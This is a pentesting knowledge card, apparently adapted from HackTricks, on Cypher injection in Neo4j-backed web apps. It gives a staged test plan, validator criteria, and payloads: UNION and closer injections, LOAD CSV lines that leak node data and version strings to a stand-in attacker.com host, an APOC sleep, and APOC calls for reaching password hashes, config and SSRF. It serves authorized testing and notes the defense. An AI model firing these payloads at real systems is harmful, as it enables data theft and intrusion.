# Cypher Injection (Neo4j)

`pentesting-web/sql-injection/cypher-injection-neo4j.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/cypher-injection-neo4j.md)

> Untrusted input concatenated into a Neo4j Cypher query lets an attacker alter query structure to read/modify graph data, exfiltrate via LOAD CSV, dump user hashes/config through APOC, and pivot to SSRF.

## Fire when you see (fingerprints)
- App backed by Neo4j building Cypher by string concatenation (e.g. MATCH (c:Character) WHERE c.name = '<input>' RETURN c)
- Neo4j error strings returned on ' " ) \' 12/0 input
- Numeric parameter where 41+2-1 behaves like 42
- APOC procedures installed/allowed (apoc.*)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* into candidate params (search, "related/recommended items", catalogue filter/facet, friend/social-graph, affiliate traversal) send `'` `"` `)` `\'` `12/0` and `' or 1=1` · *expect:* a Neo4j error (`Neo.ClientError.Statement.SyntaxError`, `org.neo4j…`, "Invalid input"), or numeric `41+2-1` behaving as `42` · *→* pass: P1 · fail: no Neo4j/APOC signal — the target fingerprints as a non-graph stack (e.g. PHP/MySQL); prior is low → stop (honest-severity: don't force this class).
- [P0.2] controlled A + B; proxy on; OAST/Collaborator ready; baseline the candidate param's clean response (row count, body, timing).

**P1 · Surface mapping**
- [P1.1] endpoints that could build Cypher by concatenation — graph-shaped features only: related/recommended items, friends/social graph, affiliate network traversal, autocomplete/search; flag any 500 that names a Neo4j or `apoc` component.

**P2 · Detection probes**
- [P2.1] *do:* error probe `'` `"` `)` `12/0` · *expect:* Neo4j syntax/parse error surfaced in body or logs · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* boolean pair `' or 1=1 //` vs `' or 1=0 //` (and `" or True //` / `" or False //`) · *expect:* result-set/content differential between true and false · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* OOB `LOAD CSV FROM 'https://COLLAB/<token>' AS b RETURN b//`; if silent, time-probe `… UNION CALL apoc.util.sleep(10000) RETURN 1 //` · *expect:* Collaborator DNS/HTTP hit, or ~10s delay vs baseline · *→* pass: P3 · fail: class not exploitable here. floor: fire the sleep ONCE — no looped time-probes (no-DoS).

**P3 · Confirmation**
- [P3.1] *do:* clause-aware closer matched to where input lands — WHERE vs node-property-map vs relationship-pattern (use the three closers in Payloads), returning a fixed marker row (`RETURN 1` via `WITH`/`UNION`) · *expect:* the injected branch runs even when the original MATCH returns no rows (marker row / unique Collaborator token appears) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] read one benign fact — `' or 1=1 RETURN c//` for a single node, or leak `dbms.components()` version via `LOAD CSV` to your Collaborator (see Payloads). *expect:* one marker row / one version string at Collaborator. floor: ONE benign marker only — scope forbids exfiltration; no bulk graph dump.
- [P4.2] (admin/APOC-gated — study then prove-existence) `apoc.systemdb.graph()` (user-hash record shape) or `apoc.config.list()` (env) — confirm ONE field exists. floor: minimal existence proof only; do NOT dump hashes/secrets/config.

**P5 · Escalation & chaining**
- [P5.1] `apoc.load.jsonParams`/`csvParams` → SSRF at an internal API (chain to **ssrf**). *expect:* Collaborator hit sourced from the Neo4j host. floor: benign OAST marker only — no internal data retrieval.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: injected param + baseline vs boolean-true/false responses + the OOB Collaborator log (unique token) + raw req/resp + timing screenshots. Run the 8-gate (is the DB really Neo4j? is input structurally altering the query? impact real vs theoretical?). Severity = demonstrated ceiling (APOC systemdb/SSRF = High/Crit; blind boolean only = Med).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (most likely "no Neo4j behind any tested param — refuted on this target") + evidence ref to this card's `## Live results` and engagement memory; refutations first-class (saves re-firing a low-prior class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator confirms structural injection by one of: a boolean differential (`' or 1=1 //` returns rows vs `' or 1=0 //` does not, repeated vs baseline), a repeatable time delta from `CALL apoc.util.sleep(10000)` (one dose vs baseline), or a unique-token OOB callback from the Neo4j host via the built-in `LOAD CSV FROM 'https://<token>.collab'`. The injected branch must run even when the original `MATCH` returns no rows (a fixed marker row via `WITH`/`UNION ... RETURN 1`). A reflected `Neo.ClientError.Statement.SyntaxError` / `org.neo4j…` parse error corroborates, but the structural/OOB signal — not the error string — is the oracle. Prove on an operator-planted marker node, never the real graph.
- **Success shapes:** error probe (`'` `"` `)` `\'` `12/0`, numeric `41+2-1`→`42`); boolean (`' or 1=1 //` vs `' or 1=0 //`, `" or True //` vs `" or False //`); clause-aware closer matched to sink — WHERE (`' OR 1=1 WITH 0 as _l00 … RETURN 1 //`), node-property-map (`'}) RETURN 1 UNION MATCH (n) … RETURN 1 //`), relationship-pattern (`'}]-() RETURN 1 UNION MATCH (n) … RETURN 1 //`); OOB `LOAD CSV` (one GET/row); APOC `apoc.util.sleep` timing; error-based `Date()` echo. A silent OOB is still confirmed by the callback (blind). Neo4j 5 uses `SHOW PROCEDURES`/`SHOW FUNCTIONS`, not `dbms.procedures()`.
- **Benign proof (floor):** ONE benign marker row / one unique OOB token; fire the sleep ONCE — no looped time-probes (no-DoS); APOC rungs (`apoc.systemdb.graph()` user-hash shape, `apoc.config.list()` env, `apoc.load.jsonParams`→SSRF) are minimal existence-proof only — do NOT dump hashes/secrets/config or retrieve internal data.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: blind boolean/timing confirmed with no data path = Medium; `LOAD CSV` OOB-only = Medium; a planted-marker read via injection = High; `apoc.systemdb` admin reach or `apoc.load.*`→internal-service SSRF = High/Critical. APOC install/allowlist is recorded as precondition.
- **Fallback:** clean deterministic oracle (boolean differential + bounded APOC sleep timing + unique-token `LOAD CSV` OOB).

**Dedup:** per-input · key = each parameter/endpoint whose input is concatenated into a Cypher query (host + route-template + the injected param) — each builder is its own parameterize/allowlist fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Errors: send ' " ) \' 12/0 or ' or 1=1 and look for a Neo4j error
- Boolean: compare ' or 1=1 // with ' or 1=0 // (or " or True // vs " or False //)
- OOB: LOAD CSV FROM 'https://attacker.com' AS b RETURN b// (built-in, fires an OAST probe)
- Time: no native sleep, use APOC: Jane' RETURN 1 UNION CALL apoc.util.sleep(10000) RETURN 1 //


## Exploitation
- Cypher comments start with // to truncate the original query
- Keep the injected part running even when the MATCH returns no rows: start a new part with WITH, or close the statement and UNION (both sides return same columns, hence RETURN 1)
- Blind exfiltration: LOAD CSV sends one GET per row; concatenate data into the URL to leak it
- Error-based echo: wrap data in Date() so the conversion error echoes it (RETURN a ORDER BY a.title,Date(keys(a)))
- If an error reveals the return variable name, ' or 1=1 RETURN c// dumps all nodes without knowing labels


## Escalation
- apoc.systemdb.graph(): read system DB incl. user hashes stored as SHA-256,<hash>,<salt>,1024 (needs admin)
- apoc.config.list()/apoc.config.map(): dump server config and env vars (needs dbms.security.procedures.unrestricted incl. apoc.*)
- apoc.load.jsonParams / apoc.load.csvParams: arbitrary HTTP method/headers/body -> SSRF against internal APIs
- apoc.convert.toJson(n): serialize a whole node to one string for exfil
- Cloud integrations reachable depending on enabled procedures


## Bypasses
- Clause-aware closing payloads depending on where input lands (WHERE clause vs node property map vs relationship pattern)
- dbms.procedures()/dbms.functions() on older Neo4j; Neo4j 5 uses SHOW PROCEDURES / SHOW FUNCTIONS


## Payloads
```
' OR 1=1 WITH 0 as _l00 <query> RETURN 1 //
'}) RETURN 1 UNION MATCH (n) <query> RETURN 1 //
'}]-() RETURN 1 UNION MATCH (n) <query> RETURN 1 //
LOAD CSV FROM 'https://attacker.com' AS b RETURN b//
' OR 1=1 WITH 1 as a MATCH (f:Flag) UNWIND keys(f) as p LOAD CSV FROM 'https://attacker.com/?'+p+'='+toString(f[p]) AS l RETURN 0 as _0 //
' OR 1=1 WITH 1 as a CALL dbms.components() YIELD name,versions,edition UNWIND versions as version LOAD CSV FROM 'https://attacker.com/?version='+version AS l RETURN 0 as _0 //
Jane' RETURN 1 UNION CALL apoc.util.sleep(10000) RETURN 1 //
```


## Tools
- APOC (Neo4j procedure library)
- OAST/collaborator server (for LOAD CSV probes)


## Notes
- Defense: parameterize values, allowlist identifiers/fragments that cannot be parameterized
- Both UNION sides must return the same columns (hence RETURN 1)
- apoc.* procedures only usable when installed and allowed


## Related
- sql-injection
- ssrf
